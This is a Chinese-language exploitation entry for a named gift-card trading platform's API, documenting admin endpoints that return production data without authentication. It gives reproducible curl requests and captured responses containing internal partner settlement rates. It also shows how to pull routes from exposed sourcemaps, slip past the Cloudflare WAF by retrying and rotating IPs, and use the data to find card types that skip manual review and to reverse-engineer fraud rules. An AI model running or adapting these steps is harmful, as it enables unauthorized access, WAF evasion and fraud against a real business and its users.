# Nosh NG（usenosh.com）api /v2 管理端字典类接口未鉴权

## 1. 结论

`api.<主域>`（管理后台 `admin.<主域>` 调用的业务 API）上有若干 **管理端专用、只读字典/配置类 GET 接口完全没有认证中间件**，
匿名请求直接返回 HTTP 200 与 MongoDB 原始文档。已确认漏鉴权的路由（同一根因，数据集各不相同）：

| 路由 | 匿名结果 | 内容 |
|---|---|---|
| `GET /v2/rejection-reasons?type=withdrawal` | 200 / ~2.1KB | 全量提现拒绝原因字典（`_id`、`rejectionReason`、`type`、`createdAt/updatedAt`、`__v`） |
| `GET /v2/rejection-reasons?type=trade&limit=2` | 200 / ~16KB | 交易类拒绝原因（含长文案） |
| `GET /v2/card/sub-categories?limit=100000` | 200 / 214,664B / 235 条 | 礼品卡子类全量：`name`、`country`、`rate`、**`partnerRate`（内部结算价）**、`minimumAcceptableAmount`、`approvalDelay`、`autoAssign`、`isActive`、`termsOfTransaction`（受理条款全文） |
| `GET /v2/card/categories`、`GET /v2/settings` | 200 | 同类字典/配置（`/v2/settings` 见知识库另一条：`usenosh-api-v2-settings-unauth-admin-config`） |

属**垂直访问控制缺失（BFLA / 管理端接口对匿名开放）** + 商业敏感信息泄露。
其中 `card/sub-categories` 是本批数据量最大、字段最敏感的一组（`partnerRate` 235 条中 186 条非空，
例如 `{"name":"AUD Steam Ecode","rate":710,"partnerRate":3.63,"minimumAcceptableAmount":20}`）。

## 2. 前置条件

- 能出网访问 `api.<主域>:443`（目标前置 Cloudflare）。
- **不需要账号 / Cookie / Authorization / API-Key**（缺失认证本身就是漏洞点，不要带任何凭据）。
- 执行机若配了系统代理，建议 `curl --noproxy '*'` 或显式指定平台代理，避免落到另一条 Cloudflare 边缘导致 502/空响应。

## 3. 路由怎么来的

不是字典爆破出来的，而是从管理后台前端静态资源还原：
`https://admin.<主域>/` 的 adminjs/CRA bundle + `*.js.map`（sourcemap 未关闭）里 grep `'/v2/'`，
可拿到管理端菜单接口全清单（`rejection-reasons`、`card/sub-categories`、`card/categories`、`settings`、`users`、`withdrawals`、`kyc`…）。
再对清单逐条做「零凭据 GET → 看是否 200 出数据」的判定。

## 4. 请求（可直接复现）

```http
GET /v2/rejection-reasons?type=withdrawal HTTP/1.1
Host: api.<主域>
Accept: application/json
Origin: https://admin.<主域>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36
```

```bash
# ① 字典样例（小、快，适合先定性）
curl -sS -o rej_w.json -w 'HTTP %{http_code} size=%{size_download}\n' \
  'https://api.<主域>/v2/rejection-reasons?type=withdrawal' \
  -H 'Accept: application/json' -H 'Origin: https://admin.<主域>' -A '<浏览器UA>'

# ② 最大数据集（214KB / 235 条）
curl -sS --tlsv1.2 --http1.1 -o subcat.json -w 'HTTP %{http_code} size=%{size_download}\n' \
  'https://api.<主域>/v2/card/sub-categories?limit=100000' \
  -H 'Accept: application/json' -H 'Origin: https://admin.<主域>' \
  -H 'Referer: https://admin.<主域>/' -A '<浏览器UA>'

# ③ 阴性对照（必做）
curl -sS -o /dev/null -w 'users/stats=%{http_code}\n' 'https://api.<主域>/v2/users/stats'   -H 'Accept: application/json' -H 'Origin: https://admin.<主域>'
curl -sS -o /dev/null -w 'wallets=%{http_code}\n'     'https://api.<主域>/v2/wallets/balance' -H 'Accept: application/json'
```

## 5. 判据

成立需同时满足：

1. 匿名 GET 返回 **HTTP 200 + `Content-Type: application/json`**，body 含 `"success": true`、`"message": "data fetched"`；
2. body 是对应业务数组/对象，且带 `_id`/`createdAt`/`__v`（Mongo 原始文档特征，说明不是种子/演示数据）；
3. **阴性对照**：同主机同前缀需要鉴权的接口返回 `401 {"success":false,"message":"unauthenticated, please try logging in again"}` —— 证明是该路由单独漏装鉴权，而非整站/整网关无鉴权；
4. 方法矩阵旁证：该路由 `PUT` 返回 401，`POST/PATCH/DELETE` 返回 404 —— 鉴权中间件存在、但没挂到 GET 上。

实测响应片段：

```json
{"message":"data fetched","success":true,
 "rejectionReasons":[{"_id":"695bc0d8637a5d5b23dcbc82","rejectionReason":"Medical Support",
 "type":"withdrawal","createdAt":"2026-01-05T13:47:04.014Z","updatedAt":"2026-01-05T13:47:04.014Z","__v":0,
 "id":"695bc0d8637a5d5b23dcbc82"}]}

{"message":"data fetched","success":true,
 "cardSubCategories":[{"_id":"61b01d0af6c6cf002b86e748","name":"AUD Steam Ecode","country":"","rate":710,
 "partnerRate":3.63,"minimumAcceptableAmount":20,"approvalDelay":0,"autoAssign":true,"isActive":true,
 "termsOfTransaction":"This is an ECODE trade. ..."}]}
```

## 6. 情报价值

- `partnerRate` vs `rate`：平台对上游/合作方的结算价与对用户挂牌价，可直接算毛利与议价空间；186/235 条非空即为完整的卡类结算价表。
- `minimumAcceptableAmount` / `approvalDelay` / `autoAssign`：受理阈值与自动派单策略 → 判断哪些卡种可绕过人工审核、下单金额卡在哪个区间。
- `termsOfTransaction`：各卡种受理条款原文，含拒单条件（与 `rejection-reasons` 组合可反推风控规则）。
- `rejection-reasons` 的 `type`（withdrawal / trade）与文案是全量风控字典：用来自查一笔单会被哪条规则拒，以及构造申诉话术。
- `_id` / `updatedAt` / `__v`：文档持续维护，说明取自生产库而非静态种子。

## 7. 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 403 + 约 4.5KB `Attention Required! | Cloudflare` HTML | 边缘 WAF 拦脚本，**不是**接口有鉴权 | 每次新建连接重试 5–10 次（实测穿透率约 40–50%）、换出口 IP；带浏览器 UA + `Origin: https://admin.<主域>` |
| 401 `unauthenticated, please try logging in again` | 这条路由确实有鉴权（或打到了需要鉴权的兄弟路由） | 换路由；用 admin bundle/sourcemap 重新核对路径；确认没带过期 Cookie 干扰 |
| 404 `{"success":false,...}` | 路径前缀/单词不对（`sub-categories` 带连字符、`rejection-reasons` 复数） | 从 `admin.<主域>` 的 `*.js` / `*.js.map` 里 grep `'/v2/'` 取原文路径 |
| 200 但 body 是 HTML/SPA | 打成了前端域名 | 管理 JSON API 在 `api.<主域>`，不是 `admin.<主域>` |
| 502 / 空响应 | 本机系统代理 | `curl --noproxy '*'`，或显式指定平台代理 |

## 8. 与已有知识库条目的关系

- `usenosh-api-v2-settings-unauth-admin-config`：同主机、同根因，路由是 `/v2/settings`（约 30KB 全量业务配置）。本条目覆盖的是 `/v2/rejection-reasons` 与 `/v2/card/sub-categories`，**路由与数据集不同、本组数据量最大**，故单独成条；两条可互为阴性/阳性对照复用。
- 同主机另有 `/v2/uploads/{userId}` 鉴权前查库 oracle、`/v2/uploads` 预签名 PUT 强制 public-read 等条目，均为不同利用点。